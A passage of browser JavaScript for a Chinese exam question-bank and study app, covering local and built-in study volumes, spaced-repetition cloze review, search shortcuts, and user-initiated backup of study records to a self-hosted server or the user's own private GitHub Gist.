      LOCAL_DRAFT.vol = vol;
      document.getElementById("volNewSave").disabled = false;
      var dims = vol.kind === "points"
        ? vol.stats.sections + " 章 / " + vol.stats.items + " 条" + (vol.stats.subs ? " / " + vol.stats.subs + " 个小标题" : "")
        : vol.stats.articles + " 篇 / " + vol.stats.paras + " 段";
      renderVolNewMsg("判为「" + vol.kindLabel + "」：" + dims + " · " + vol.stats.chars + " 字。看着对就存。");
    });
    on("volNewSave", "click", function () {
      var vol = LOCAL_DRAFT.vol;
      if (!vol) return;
      var list = localVols();
      list.push(vol);
      if (!localVolSave(list)) {
        renderVolNewMsg("这台设备的 localStorage 装不下了（上限约 5MB）。这卷 " +
          Math.round(JSON.stringify(vol).length / 1024) + "KB，删旧卷或拆小再存。", true);
        return;
      }
      document.getElementById("volNewBody").value = "";
      document.getElementById("volNewTitle").value = "";
      document.getElementById("volNewSave").disabled = true;
      LOCAL_DRAFT.vol = null;
      box.hidden = true;
      renderVolList();
    });
  }

  function startMixReview() {
    var built = (VOL.idx && VOL.idx.volumes) || [];
    var jobs = built.map(function (m) {
      return volFetch("data/knowledge/" + m.file).catch(function () { return null; });
    });
    Promise.all(jobs).then(function (vs) {
      var vols = vs.filter(Boolean).concat(localVols());
      var units = [];
      vols.forEach(function (v) {
        buildUnits(v).forEach(function (u) {
          if (u.sep || u.nav) return;
          u.vid = v.id;
          u.vname = v.title;
          units.push(u);
        });
      });
      MIX.units = units;
      MIX.vols = vols;
      VOL.vol = { id: "mix", title: "跨卷复习", kind: "mix", stats: {} };
      VOL.units = [];
      VOL.mode = "mix";
      VOL.i = 0;
      showVolStage();
    });
  }

  /* ---------- 云同步：给静态站补一条跨设备的路 ---------- */
  var SYNC_KEY = "tikuHub.sync.v1";

  function syncCfg() {
    try { return JSON.parse(localStorage.getItem(SYNC_KEY) || "{}") || {}; } catch (e) { return {}; }
  }
  function syncCfgSave(o) {
    try { localStorage.setItem(SYNC_KEY, JSON.stringify(o)); } catch (e) {}
  }
  function syncBase() {
    var inp = document.getElementById("syncUrl");
    var v = (inp && inp.value ? inp.value : (syncCfg().url || ""));
    return v.trim().replace(/\/+$/, "");
  }
  function syncToken() {
    var inp = document.getElementById("syncToken");
    return (inp && inp.value ? inp.value : (syncCfg().token || ""));
  }
  function syncMsg(t, warn) {
    var el = document.getElementById("syncMsg");
    if (!el) return;
    el.textContent = t;
    el.className = "vmsg" + (warn ? " warn" : "");
  }
  function syncKeyName() {
    var k = (document.getElementById("syncKey") || {}).value || "tiku-hub-main";
    return k.replace(/[^\w\-.]/g, "") || "tiku-hub-main";
  }
  function syncHead(json) {
    var h = { "X-Sync-Token": syncToken() };
    if (json) h["Content-Type"] = "application/json";
    return h;
  }
  function syncLocalSize() {
    var n = 0;
    ["tikuHub.v2", "tikuHub.vol.v1", "tikuHub.cloud.v1", "tikuHub.volLocal.v1", "tikuHub.set.v1"].forEach(function (k) {
      n += (localStorage.getItem(k) || "").length;
    });
    return Math.round(n / 1024);
  }

  function syncPack() {
    return {
      v: 2,
      at: new Date().toISOString(),
      store: store,
      vol: volStore(),
      cloud: (function () { try { return JSON.parse(localStorage.getItem("tikuHub.cloud.v1") || "{}"); } catch (e) { return {}; } })(),
      volLocal: localVols(),
      set: SET
    };
  }

  /* ---------- 第二后端：GitHub Gist（不用自建服务器） ---------- */
  function syncKind() {
    var el = document.getElementById("syncKind");
    return (el && el.value) || "http";
  }
  function syncApplyKind() {
    var k = syncKind();
    var hr = document.getElementById("syncHttpRow"), kr = document.getElementById("syncKeyRow"),
        gr = document.getElementById("syncGistRow"), lab = document.getElementById("syncTokenLab");
    if (hr) hr.hidden = k !== "http";
    if (kr) kr.hidden = k !== "http";
    if (gr) gr.hidden = k !== "gist";
    if (lab) lab.textContent = k === "gist" ? "GitHub Token" : "同步口令";
    var tok = document.getElementById("syncToken");
    if (tok) tok.placeholder = k === "gist"
      ? "paste 贴一个只有 gist 权限的 token"
      : "服务端启动时的 SYNC_TOKEN";
    syncMsg(k === "gist"
      ? "Gist 方式不要服务器：一个私有 Gist 存一份记录，token 只存在这台设备。"
      : "上传的是这台设备的全部记录：做题进度、错题、自建卷、显示设置。口令只存在本机。");
  }
  function gistBase() {
    var c = syncCfg();
    return (c.gistBase || "https://api.github.com").replace(/\/+$/, "");
  }
  function gistHead(tok, json) {
    var h = { "Authorization": "Bearer " + tok, "Accept": "application/vnd.github+json" };
    if (json) h["Content-Type"] = "application/json";
    return h;
  }
  function gistDoTest() {
    var tok = syncToken();
    if (!tok) return syncMsg("先填 GitHub Token：Settings → Developer settings → Tokens，勾 gist 就够", true);
    var cfg = syncCfg();
    fetch(gistBase() + "/user", { headers: gistHead(tok, false), cache: "no-store" })
      .then(function (r) {
        if (r.status === 401) throw new Error("Token 无效或已过期");
        if (!r.ok) throw new Error("GitHub 返回 " + r.status);
        return r.json();
      })
      .then(function (j) {
        syncMsg("Token 有效（" + j.login + "）" +
          (cfg.gist ? " · 已绑定 Gist " + cfg.gist.slice(0, 8) + "…" : " · 还没有 Gist，第一次上传会自动建一个私有 Gist"));
      })
      .catch(function (e) { syncMsg(e.message, true); });
  }
  function gistDoPush() {
    var tok = syncToken();
    if (!tok) return syncMsg("先填 GitHub Token", true);
    var js = JSON.stringify(syncPack());
    if (js.length > 900000) {
      return syncMsg("记录已 " + Math.round(js.length / 1024) + "KB，接近 Gist 单文件 1MB 上限，改用自建服务更稳", true);
    }
    var cfg = syncCfg(), id = cfg.gist || "";
    var body = {
      description: "tiku-hub 跨设备记录（做题进度 / 卷记忆 / 自建卷 / 显示设置）",
      public: false,
      files: { "tiku-hub.json": { content: js } }
    };
    fetch(id ? gistBase() + "/gists/" + id : gistBase() + "/gists", {
      method: id ? "PATCH" : "POST", headers: gistHead(tok, true), body: JSON.stringify(body)
    }).then(function (r) {
      if (r.status === 401) throw new Error("Token 无效或已过期");
      if (r.status === 403) throw new Error("Token 没有 gist 权限（去 Settings 重新勾）");
      if (r.status === 404) { var c0 = syncCfg(); delete c0.gist; syncCfgSave(c0); throw new Error("那个 Gist 没了（可能被删），已解绑，再点一次会新建"); }
      if (!r.ok) throw new Error("GitHub 返回 " + r.status);
      return r.json();
    }).then(function (j) {
      cfg.gist = j.id; cfg.gistAt = j.updated_at; cfg.kind = "gist"; syncCfgSave(cfg);
      var gi = document.getElementById("syncGist");
      if (gi) gi.value = j.id;
      syncMsg("已传到 Gist " + j.id.slice(0, 8) + "… · " + Math.round(js.length / 1024) +
        "KB · " + j.updated_at + " · 别的设备填这个 Gist ID 就能取");
    }).catch(function (e) { syncMsg(e.message, true); });
  }
  function gistDoPull() {
    var tok = syncToken(), cfg = syncCfg();
    var id = (document.getElementById("syncGist") || {}).value || cfg.gist || "";
    if (!tok) return syncMsg("先填 GitHub Token", true);
    if (!id) return syncMsg("先在这台设备上传一次；或在别的设备点上传后把 Gist ID 抄过来填上", true);
    fetch(gistBase() + "/gists/" + id.trim(), { headers: gistHead(tok, false), cache: "no-store" })
      .then(function (r) {
        if (r.status === 401) throw new Error("Token 无效");
        if (r.status === 404) throw new Error("没有这个 Gist（ID 不对，或它不是你的）");
        if (!r.ok) throw new Error("GitHub 返回 " + r.status);
        return r.json();
      })
      .then(function (j) {
        var f = j.files && j.files["tiku-hub.json"];
        if (!f) throw new Error("这个 Gist 里没有 tiku-hub.json");
        if (f.truncated) throw new Error("文件太大，GitHub 只回了截断内容，改用自建服务");
        var p = JSON.parse(f.content);
        if (!confirm("会用 Gist 里这份（" + (p.at || j.updated_at) + "）覆盖本机记录，继续？")) return;
        localStorage.setItem("tikuHub.v2", JSON.stringify(p.store || {}));
        localStorage.setItem("tikuHub.vol.v1", JSON.stringify(p.vol || {}));
        if (p.cloud) localStorage.setItem("tikuHub.cloud.v1", JSON.stringify(p.cloud));
        localStorage.setItem("tikuHub.volLocal.v1", JSON.stringify(p.volLocal || []));
        localStorage.setItem("tikuHub.set.v1", JSON.stringify(p.set || {}));
        cfg.gist = j.id; cfg.gistAt = j.updated_at; cfg.kind = "gist"; syncCfgSave(cfg);
        syncMsg("已恢复，正在重载页面…");
        setTimeout(function () { location.reload(); }, 600);
      })
      .catch(function (e) { syncMsg(e.message, true); });
  }

  function syncDoTest() {
    var base = syncBase();
    if (!base) return syncMsg("先填服务地址，例如 http://127.0.0.1:8787", true);
    fetch(base + "/api/health", { cache: "no-store" }).then(function (r) {
      return r.json();
    }).then(function (j) {
      var c = syncCfg();
      syncMsg("连上了：" + j.service + " · 云端现有 " + j.items + " 个键 · 本机待传 " + syncLocalSize() + "KB" +
        (c.ver ? " · 上次同步版本 v" + c.ver : " · 还没传过"));
    }).catch(function (e) {
      syncMsg("连不上：" + e.message + "（检查地址、端口、防火墙和 HTTPS）", true);
    });
  }

  function syncDoPush(force) {
    var base = syncBase(), cfg = syncCfg();
    if (!base) return syncMsg("先填服务地址", true);
    if (!syncToken()) return syncMsg("先填口令再上传", true);
    var body = JSON.stringify({ payload: syncPack(), base_ver: force ? null : (cfg.ver || 0) });
    fetch(base + "/api/state/" + syncKeyName(), {
      method: "PUT", headers: syncHead(true), body: body
    }).then(function (r) {
      if (r.status === 409) {
        return r.json().then(function (j) {
          var f = document.getElementById("syncForce");
          if (f) f.hidden = false;
          throw new Error("云端已是 v" + j.ver + "，比本地新。确认要以本机为准就点「强制覆盖云端」。");
        });
      }
      if (r.status === 401) throw new Error("口令不对，服务端不认。");
      if (!r.ok) throw new Error("服务端返回 " + r.status);
      return r.json();
    }).then(function (j) {
      cfg.ver = j.ver; cfg.at = j.updated; syncCfgSave(cfg);
      var f = document.getElementById("syncForce");
      if (f) f.hidden = true;
      syncMsg("已上传：v" + j.ver + " · " + syncLocalSize() + "KB · " + j.updated);
    }).catch(function (e) {
      syncMsg(e.message, true);
    });
  }

  function syncDoPull() {
    var base = syncBase(), cfg = syncCfg();
    if (!base) return syncMsg("先填服务地址", true);
    if (!syncToken()) return syncMsg("先填口令再取", true);
    fetch(base + "/api/state/" + syncKeyName(), { headers: syncHead(false), cache: "no-store" })
      .then(function (r) {
        if (r.status === 404) throw new Error("云端还没有这份记录，先上传一次。");
        if (r.status === 401) throw new Error("口令不对。");
        if (!r.ok) throw new Error("服务端返回 " + r.status);
        return r.json();
      })
      .then(function (j) {
        var p = j.payload || {};
        if (!confirm("云端 v" + j.ver + "（" + j.updated + "）会覆盖本机记录，继续？")) return;
        localStorage.setItem("tikuHub.v2", JSON.stringify(p.store || {}));
        localStorage.setItem("tikuHub.vol.v1", JSON.stringify(p.vol || {}));
        if (p.cloud) localStorage.setItem("tikuHub.cloud.v1", JSON.stringify(p.cloud));
        localStorage.setItem("tikuHub.volLocal.v1", JSON.stringify(p.volLocal || []));
        localStorage.setItem("tikuHub.set.v1", JSON.stringify(p.set || {}));
        cfg.ver = j.ver; cfg.at = j.updated; syncCfgSave(cfg);
        syncMsg("已恢复 v" + j.ver + "，正在重载页面…");
        setTimeout(function () { location.reload(); }, 600);
      })
      .catch(function (e) { syncMsg(e.message, true); });
  }

  function bindSync() {
    var open = document.getElementById("syncOpen");
    var box = document.getElementById("syncBox");
    if (!open || !box) return;
    var cfg = syncCfg();
    open.addEventListener("click", function (e) {
      e.preventDefault();
      box.hidden = false;
      var u = document.getElementById("syncUrl"), t = document.getElementById("syncToken"), k = document.getElementById("syncKey");
      if (cfg.url) u.value = cfg.url;
      if (cfg.token) t.value = cfg.token;
      if (cfg.key) k.value = cfg.key;
      if (!u.value && location.protocol !== "file:") u.placeholder = location.origin.replace(/\d+$/, "8787");
      var kind = document.getElementById("syncKind");
      if (kind && cfg.kind) kind.value = cfg.kind;
      var gi = document.getElementById("syncGist");
      if (gi && cfg.gist) gi.value = cfg.gist;
      syncApplyKind();
    });
    on("syncX", "click", function () {
      var c = syncCfg();
      c.url = (document.getElementById("syncUrl").value || "").trim();
      c.token = document.getElementById("syncToken").value || "";
      c.key = syncKeyName();
      syncCfgSave(c);
      box.hidden = true;
    });
    var kd = document.getElementById("syncKind");
    if (kd) kd.addEventListener("change", syncApplyKind);
    on("syncTest", "click", function () { return syncKind() === "gist" ? gistDoTest() : syncDoTest(); });
    on("syncPush", "click", function () {
      if (syncKind() === "gist") { gistDoPush(); return; }
      syncCfgSave((function () {
        var c = syncCfg();
        c.url = (document.getElementById("syncUrl").value || "").trim();
        c.token = document.getElementById("syncToken").value || "";
        c.key = syncKeyName();
        return c;
      })());
      syncDoPush(false);
    });
    on("syncForce", "click", function () { syncDoPush(true); });
    on("syncPull", "click", function () { return syncKind() === "gist" ? gistDoPull() : syncDoPull(); });
  }

  function initVolumes() {
    var box = document.getElementById("volList");
    if (!box) return;
    volFetch("data/knowledge/index.json").then(function (idx) {
      VOL.idx = idx;
      renderVolList();
    }).catch(function () {
      VOL.idx = { volumes: [], updated: "" };
      renderVolList();
      var tip = document.createElement("div");
      tip.className = "vnote";
      tip.textContent = "内置卷索引读不到。" + (location.protocol === "file:"
        ? "直接双击打开 HTML 时，浏览器禁止读取本地 JSON；请用 HTTP 方式打开。"
        : "检查 data/knowledge/index.json 是否随站点发布。") + "本机自建的卷照常可用。";
      box.appendChild(tip);
    });
  }

  function renderVolList() {
    var box = document.getElementById("volList");
    if (!box) return;
    var vols = allVols();
    if (!vols.length) { box.innerHTML = '<div class="vnote">还没有卷。</div>'; return; }
    var dueAll = 0;
    vols.forEach(function (v) { dueAll += volStat(v.id, volTotal(v)).due; });
    var mixBar = '<div class="volmix"><div><b>' + dueAll + '</b> 条今天到期（' + vols.length + ' 卷合计）</div>' +
      '<button class="btn-line" data-mix="1"' + (dueAll ? '' : ' disabled') + '>跨卷复习</button></div>';
    var pgCard = '<div class="pgcard" id="pgCard" hidden></div>';
    box.innerHTML = pgCard + mixBar + vols.map(function (v) {
      var total = volTotal(v), s = volStat(v.id, total);
      var pct = total ? Math.round(s.done / total * 100) : 0;
      var dims = v.kind === "points"
        ? v.stats.sections + " 章 / " + v.stats.items + " 条"
        : v.stats.articles + " 篇 / " + v.stats.paras + " 段";
      return '<div class="vol-row">' +
        '<div><div class="vt"><span class="vkind ' + esc(v.kind) + '">' + esc(v.kind) + '</span><h3>' +
        esc(v.title) + '</h3></div>' +
        '<div class="vsub">' + esc(v.kindLabel) + ' · ' + dims + ' · ' + (v.stats.chars || 0) + ' 字 · 录入 ' + esc(v.ingestedAt || "—") + '</div>' +
        '<div class="vbar"><i style="width:' + pct + '%"></i></div>' +
        '<div class="vsub">已过 ' + s.done + ' / ' + total + ' · 掌握 ' + s.mast + ' · 今日到期 ' + s.due + '</div></div>' +
        '<div class="vact">' + (v.local ? '<button class="btn-line del" data-delvol="' + esc(v.id) + '">删</button>' : '') +
        (v.file || v.local ? '<button class="btn-line rdbtn" data-readvol="' + esc(v.id) + '">读</button>' : '') +
        '<button class="btn-line" data-vol="' + esc(v.id) + '">打开</button></div>' +
        '</div>';
    }).join("");
    var foot = document.getElementById("volFoot");
    if (foot) foot.textContent = "data/knowledge · " + vols.length + " 卷 · " + (VOL.idx.updated || "");
    var lb = document.getElementById("volNewBtn");
    if (lb && !VOL.idx) lb.textContent = "新建一卷";
    pgCardPaint();
  }

  /* 知识卷列表顶上的"篇式练习"入口：读一节知识点，篇末就测本节（数据在 data/passage） */
  function pgCardPaint() {
    var card = document.getElementById("pgCard");
    if (!card || card.getAttribute("data-done") === "1") return;
    fetch(BASE + "data/passage/index.json?v=" + Date.now()).then(function (r) { return r.json(); })
      .then(function (d) {
        if (!d || !(d.vols || []).length) return;
        card.setAttribute("data-done", "1");
        var rec = {};
        try { rec = JSON.parse(localStorage.getItem("ld.pg.rec") || "{}") || {}; } catch (e) { rec = {}; }
        var sum = function (vid) {
          var v = rec[vid] || {}, dd = 0, rr = 0;
          for (var k in v) { if (v.hasOwnProperty(k)) { dd += v[k].d || 0; rr += v[k].r || 0; } }
          return { d: dd, r: rr };
        };
        card.hidden = false;
        card.innerHTML = '<h4>篇式练习 · 一节知识点读完就地自测</h4>' +
          '<div class="pgs">正文五段（原理 / 配置 / 考点 / 实验 / 延伸）读完，篇末就是本节 5 道配套题；判完给原文解析，正确率只记首次。</div>' +
          '<div class="pgr">' + d.vols.map(function (v) {
            var s = sum(v.id);
            return '<button type="button" data-pgv="' + esc(v.id) + '"><span>' + esc(v.title) + '</span><small>' +
              v.stats.lessons + " 节 · " + v.stats.questions + " 题" +
              (s.d ? " · 已练 " + s.d + " · " + Math.round(s.r / s.d * 100) + "%" : "") + "</small></button>";
          }).join("") + "</div>" +
          '<div class="pgr"><a class="pgr-a" href="' + BASE + 'p/" target="_blank" rel="noopener">' +
          "阅读版 · 一节一址，能逐章对翻 ↗</a></div>";
        [].forEach.call(card.querySelectorAll("[data-pgv]"), function (b) {
          b.addEventListener("click", function () {
            var vid = b.getAttribute("data-pgv");
            if (window.__LD_OPEN_PG) window.__LD_OPEN_PG(vid);
          });
        });
      }).catch(function () {});
  }

  function buildUnits(vol) {
    var us = [];
    if (vol.kind === "points") {
      (vol.sections || []).forEach(function (sec, si) {
        us.push({ sep: true, kind: "sec", si: si, title: sec.title, paras: sec.preface || [] });
        (sec.items || []).forEach(function (it) {
          if (it.sub) { us.push({ sep: true, kind: "sub", si: si, title: it.sub, paras: it.paras || [] }); return; }
          us.push({ uid: it.id, si: si, sec: sec.title, n: it.n, text: it.text, detail: it.detail || [] });
        });
        (sec.notes || []).forEach(function (t, ni) {
          us.push({ uid: sec.id + "-n" + ni, si: si, sec: sec.title, text: t, detail: [] });
        });
      });
    } else {
      (vol.articles || []).forEach(function (a, ai) {
        us.push({ sep: true, kind: "sec", si: ai, title: a.title, paras: a.when ? ["（" + a.when + "）"] : [] });
        (a.paras || []).forEach(function (p, pi) {
          us.push({ uid: a.id + "-p" + (pi + 1), si: ai, sec: a.title, text: p, detail: [],
            nav: p.length < 18 });
        });
      });
    }
    return us;
  }

  function openVol(id) {
    var meta = allVols().filter(function (v) { return v.id === id; })[0];
    if (!meta) return;
    if (VOL.vol && VOL.vol.id === id) { showVolStage(); return; }
    var load = meta.local
      ? Promise.resolve(localVols().filter(function (v) { return v.id === id; })[0])
      : volFetch("data/knowledge/" + meta.file);
    load.then(function (vol) {
      if (!vol) throw new Error("本机卷已不存在");
      VOL.vol = vol;
      VOL.units = buildUnits(vol);
      VOL.i = 0; VOL.sel = 0; VOL.mode = "read";
      showVolStage();
    }).catch(function (e) {
      alert("这卷读不到：" + e.message);
    });
  }

  function showVolStage() {
    document.getElementById("volStage").hidden = false;
    document.body.style.overflow = "hidden";
    renderVolAll();
  }
  function hideVolStage() {
    document.getElementById("volStage").hidden = true;
    document.body.style.overflow = "";
    renderVolList();
  }

  function renderVolAll() {
    if (!VOL.vol) return;
    if (VOL.mode === "mix") {
      document.getElementById("volName").textContent = "跨卷复习";
      document.getElementById("volProg").textContent = "到期 " + unitsForRecall().length + " 条 / 共 " + MIX.units.length + " 条";
      Array.prototype.forEach.call(document.querySelectorAll("#volModes .chip"), function (c) {
        c.classList.remove("on");
      });
      document.getElementById("volSide").innerHTML = '<div class="lvlab">涉及 ' + MIX.vols.length + ' 卷</div>';
      renderVolRecall();
      return;
    }
    document.getElementById("volName").textContent = VOL.vol.title;
    var total = VOL.units.filter(function (u) { return !u.sep && !u.nav; }).length;
    var s = volStat(VOL.vol.id, total);
    document.getElementById("volProg").textContent = "过 " + s.done + " / " + total + " · 掌握 " + s.mast;
    Array.prototype.forEach.call(document.querySelectorAll("#volModes .chip"), function (c) {
      c.classList.toggle("on", c.getAttribute("data-vm") === VOL.mode);
    });
    renderVolSide();
    if (VOL.mode === "read") renderVolRead(); else renderVolRecall();
  }

  function renderVolSide() {
    var el = document.getElementById("volSide");
    if (!el) return;
    var heads = [];
    VOL.units.forEach(function (u, i) { if (u.sep && u.kind === "sec") heads.push({ u: u, i: i }); });
    var lvNames = ["轻", "中", "重"];
    var lvRow = '<div class="lvlab">遮住多少</div><div class="lvrow">' +
      [1, 2, 3].map(function (l) {
        return '<button data-lv="' + l + '" class="' + (VOL.level === l ? "on" : "") + '">' + lvNames[l - 1] + '</button>';
      }).join("") + '</div><div class="lvlab">章节</div>';
    el.innerHTML = lvRow + heads.map(function (h, n) {
      return '<button data-sec="' + h.i + '" class="' + (VOL.sel === h.i ? "on" : "") + '">' +
        '<span class="mono">' + ("0" + (n + 1)).slice(-2) + '</span> ' + esc(h.u.title) + '</button>';
    }).join("");
  }

  function renderVolRead() {
    var out = ['<div class="volmain-in">'], open = false, st = volStore(), vid = VOL.vol.id;
    VOL.units.forEach(function (u) {
      if (u.sep && u.kind === "sec") {
        if (open) out.push('</section>');
        out.push('<section class="vsec" data-secblock="' + (u.si) + '"><h3>' + esc(u.title) + '</h3>');
        open = true;
        (u.paras || []).forEach(function (p) {
          out.push('<div class="vitem"><div class="vn"></div><div class="vx">' + esc(p) + '</div></div>');
        });
      } else if (u.sep) {
        out.push('<div class="vitem"><div class="vn"></div><div class="vsub-h">' + esc(u.title) + '</div></div>');
        (u.paras || []).forEach(function (p) {
          out.push('<div class="vitem"><div class="vn"></div><div class="vsub-d">' + esc(p) + '</div></div>');
        });
      } else if (u.nav) {
        out.push('<div class="vitem"><div class="vn"></div><div class="vsub-h">' + esc(u.text) + '</div></div>');
      } else {
        var rec = st[vid + ":" + u.uid];
        var dot = rec ? (rec.b >= 3 ? '<span class="vdot g"></span>' : '<span class="vdot y"></span>') : '';
        out.push('<div class="vitem"><div class="vn">' + esc(u.n || "·") + dot + '</div><div><div class="vx">' +
          esc(u.text) + '</div>');
        (u.detail || []).forEach(function (d) { out.push('<div class="vd">' + esc(d) + '</div>'); });
        out.push('</div></div>');
      }
    });
    if (open) out.push('</section>');
    out.push('</div>');
    var el = document.getElementById("volMain");
    el.innerHTML = out.join("");
    el.scrollTop = 0;
  }

  function unitsForRecall() {
    if (VOL.mode === "mix") {
      var now0 = Date.now(), st0 = volStore();
      return MIX.units.filter(function (u) {
        var r = st0[u.vid + ":" + u.uid];
        return !r || (r.next || 0) <= now0;
      });
    }
    var list = VOL.units.filter(function (u) { return !u.sep && !u.nav; });
    if (VOL.mode === "due") {
      var st = volStore(), now = Date.now(), vid = VOL.vol.id;
      list = list.filter(function (u) {
        var r = st[vid + ":" + u.uid];
        return !r || (r.next || 0) <= now;
      });
    }
    return list;
  }

  function clozeParts(text, level) {
    var s = String(text || ""), at = -1, base = 26, m;
    m = s.match(/“([^”]{2,60})”/);
    if (m) { at = m.index + 1; base = m[0].length - 2; }
    if (at < 0) { m = s.match(/《([^》]{2,40})》/); if (m) { at = m.index + 1; base = m[0].length - 2; } }
    if (at < 0) { m = s.match(/\d{4}年/); if (m) { at = m.index; base = m[0].length; } }
    if (at < 0) { var i1 = s.indexOf("是"); if (i1 > 6 && s.length - i1 > 8) { at = i1 + 1; base = 26; } }
    if (at < 0) { var i2 = s.indexOf("，"); if (i2 > 6) { at = i2 + 1; base = 28; } }
    if (at < 0) { at = Math.floor(s.length * 0.55); base = s.length - at; }

    var rest = s.slice(at), stop = rest.indexOf("。");
    var len = base;
    if (level === 1) len = Math.min(base, 12);
    if (level === 3) len = stop > 0 ? stop : Math.min(base, 60);
    if (stop > 0 && len > stop) len = stop;
    if (len < 3) len = Math.min(3, rest.length);
    return cut(s, at, len);
  }
  function cut(s, at, len) {
    return { head: s.slice(0, at), ans: s.slice(at, at + len), tail: s.slice(at + len) };
  }

  function renderVolRecall() {
    var el = document.getElementById("volMain");
    var list = unitsForRecall();
    if (!list.length) {
      el.innerHTML = '<div class="volmain-in"><div class="vcounter">这一档没有待记的条目，换「挖空回忆」继续。</div></div>';
      return;
    }
    if (VOL.i < 0 || VOL.i >= list.length) VOL.i = 0;
    var u = list[VOL.i], c = clozeParts(u.text, VOL.level);
    var rec = volStore()[VOL.vol.id + ":" + u.uid] || {};
    var bar = (VOL.mode === "mix" ? "跨卷到期 " : (VOL.mode === "due" ? "今日到期 " : "")) +
      (VOL.i + 1) + " / " + list.length +
      " · " + (u.vname ? esc(u.vname) + " · " : "") + esc(u.sec) +
      (u.n ? " · 第 " + esc(u.n) + " 条" : "") +
      (rec.b ? " · 已过 " + rec.b + " 档" : "");
    var out = '<div class="volmain-in"><div class="vcounter">' + bar + '</div>' +
      '<div class="rc"><div class="rl">先看线索，点开色块对答案</div>' +
      '<div class="rt">' + esc(c.head) + '<span class="cz" data-ans="1">' + esc(c.ans) + '</span>' + esc(c.tail) + '</div>';
    if ((u.detail || []).length) {
      out += '<div class="rk">' + (u.detail || []).map(function (d) { return esc(d); }).join('<br>') + '</div>';
    }
    out += '<div class="rj" id="volJudgeRow" hidden>' +
      '<button class="ok" data-j="ok">记住了</button>' +
      '<button data-j="meh">有点糊</button>' +
      '<button class="no" data-j="no">忘了</button>' +
      '<span class="cap">升档就隔更久再来：1 → 3 → 7 → 21 天</span></div></div></div>';
    el.innerHTML = out;
  }

  function judgeUnit(grade) {
    var list = unitsForRecall();
    var u = list[VOL.i];
    if (!u) return;
    var key = (u.vid || VOL.vol.id) + ":" + u.uid, all = volStore(), r = all[key] || { b: 0, h: 0, m: 0 };
    if (grade === "ok") { r.b = Math.min(4, (r.b || 0) + 1); r.h = (r.h || 0) + 1; }
    else if (grade === "no") { r.b = 0; r.m = (r.m || 0) + 1; }
    else { r.m = (r.m || 0) + 1; }
    r.next = Date.now() + (BOX_GAP[Math.min(4, r.b || 0)] || 0) * 86400000;
    all[key] = r;
    volSave(all);
    VOL.i = list.length > 1 ? (VOL.i + 1) % list.length : 0;
    renderVolAll();
  }

  function bindVolumes() {
    var list = document.getElementById("volList");
    if (list) list.addEventListener("click", function (e) {
      if (e.target.closest("[data-mix]")) { startMixReview(); return; }
      var d = e.target.closest("[data-delvol]");
      if (d) {
        var did = d.getAttribute("data-delvol");
        if (!confirm("删掉这卷？只删本机这一份，站内内置卷不受影响。")) return;
        localVolSave(localVols().filter(function (v) { return v.id !== did; }));
        if (VOL.vol && VOL.vol.id === did) { VOL.vol = null; }
        renderVolList();
        return;
      }
      var rb = e.target.closest("[data-readvol]");
      if (rb) { rdOpen(rb.getAttribute("data-readvol")); return; }
      var b = e.target.closest("[data-vol]");
      if (b) openVol(b.getAttribute("data-vol"));
    });
    on("volBack", "click", hideVolStage);
    var modes = document.getElementById("volModes");
    if (modes) modes.addEventListener("click", function (e) {
      var c = e.target.closest("[data-vm]");
      if (!c) return;
      VOL.mode = c.getAttribute("data-vm");
      VOL.i = 0;
      renderVolAll();
    });
    var side = document.getElementById("volSide");
    if (side) side.addEventListener("click", function (e) {
      var lvb = e.target.closest("[data-lv]");
      if (lvb) {
        VOL.level = parseInt(lvb.getAttribute("data-lv"), 10) || 2;
        renderVolSide();
        if (VOL.mode !== "read") renderVolRecall();
        return;
      }
      var b = e.target.closest("[data-sec]");
      if (!b) return;
      var pos = parseInt(b.getAttribute("data-sec"), 10);
      VOL.sel = pos;
      renderVolSide();
      if (VOL.mode === "read") {
        var blk = document.querySelector('[data-secblock="' + (VOL.units[pos].si) + '"]');
        if (blk) blk.scrollIntoView({ block: "start" });
      } else {
        var si = VOL.units[pos].si, list2 = unitsForRecall();
        for (var i = 0; i < list2.length; i++) {
          if (list2[i].si === si) { VOL.i = i; break; }
        }
        renderVolRecall();
      }
    });
    var main = document.getElementById("volMain");
    if (main) main.addEventListener("click", function (e) {
      var cz = e.target.closest(".cz");
      if (cz) {
        cz.classList.add("on");
        var row = document.getElementById("volJudgeRow");
        if (row) row.hidden = false;
        return;
      }
      var j = e.target.closest("[data-j]");
      if (j) judgeUnit(j.getAttribute("data-j"));
    });
  }

  /* ---------- 事件 ---------- */
  function on(id, ev, fn) {
    var el = document.getElementById(id);
    if (el) el.addEventListener(ev, fn);
  }

  function markModes() {
    Array.prototype.forEach.call(document.querySelectorAll(".modes .chip"), function (c) {
      c.classList.toggle("on", c.getAttribute("data-mode") === S.mode);
    });
  }

  on("startMain", "click", function () { openDrill("hcia", "seq"); });
  on("startHard", "click", function () { openDrill("hcia", "hard"); });
  on("startToday", "click", openToday);
  on("openSearch", "click", function (e) { if (e) e.preventDefault(); openSearch(); });
  on("sGo", "click", runSearch);
  (function () {
    var inp = document.getElementById("sInput");
    if (!inp) return;
    inp.addEventListener("keydown", function (e) {
      if (e.key === "Enter") { e.preventDefault(); runSearch(); }
    });
    var tm = null;
    inp.addEventListener("input", function () {
      clearTimeout(tm);
      tm = setTimeout(runSearch, 140);
    });
    ["sScope", "sType"].forEach(function (id) {
      var el = document.getElementById(id);
      if (el) el.addEventListener("change", runSearch);
    });
    /* 磁贴 / 小模块 chips / 题型 chips：都写进隐藏的原生 select，逻辑照旧 */
    ["sTiles", "sSub"].forEach(function (id) {
      var box = document.getElementById(id);
      if (!box) return;
      box.addEventListener("click", function (e) {
        var b = e.target.closest("[data-scope]");
        if (!b) return;
        e.preventDefault();
        setSearchScope(b.getAttribute("data-scope"));
        try { inp.focus(); } catch (err) {}
      });
    });
    var filt = document.getElementById("sFilter");
    if (filt) {
      filt.addEventListener("click", function (e) {
        var b = e.target.closest("[data-ty]");
        if (!b) return;
        var ty = b.getAttribute("data-ty");
        Array.prototype.forEach.call(filt.querySelectorAll("[data-ty]"), function (x) {
          x.classList.toggle("on", x === b);
        });
        var sel = document.getElementById("sType");
        if (sel) { sel.value = ty; }
        if (inp.value.trim()) runSearch();
      });
    }
  })();

  /* 快捷键：Ctrl/Cmd+K 直接搜题，/ 也可（避免在输入框里触发） */
  document.addEventListener("keydown", function (e) {
    var tag = (e.target && e.target.tagName || "").toLowerCase();
    var typing = tag === "input" || tag === "textarea" || tag === "select" || (e.target && e.target.isContentEditable);
    if ((e.key === "k" || e.key === "K") && (e.ctrlKey || e.metaKey)) {
      e.preventDefault(); openSearch(); return;
    }
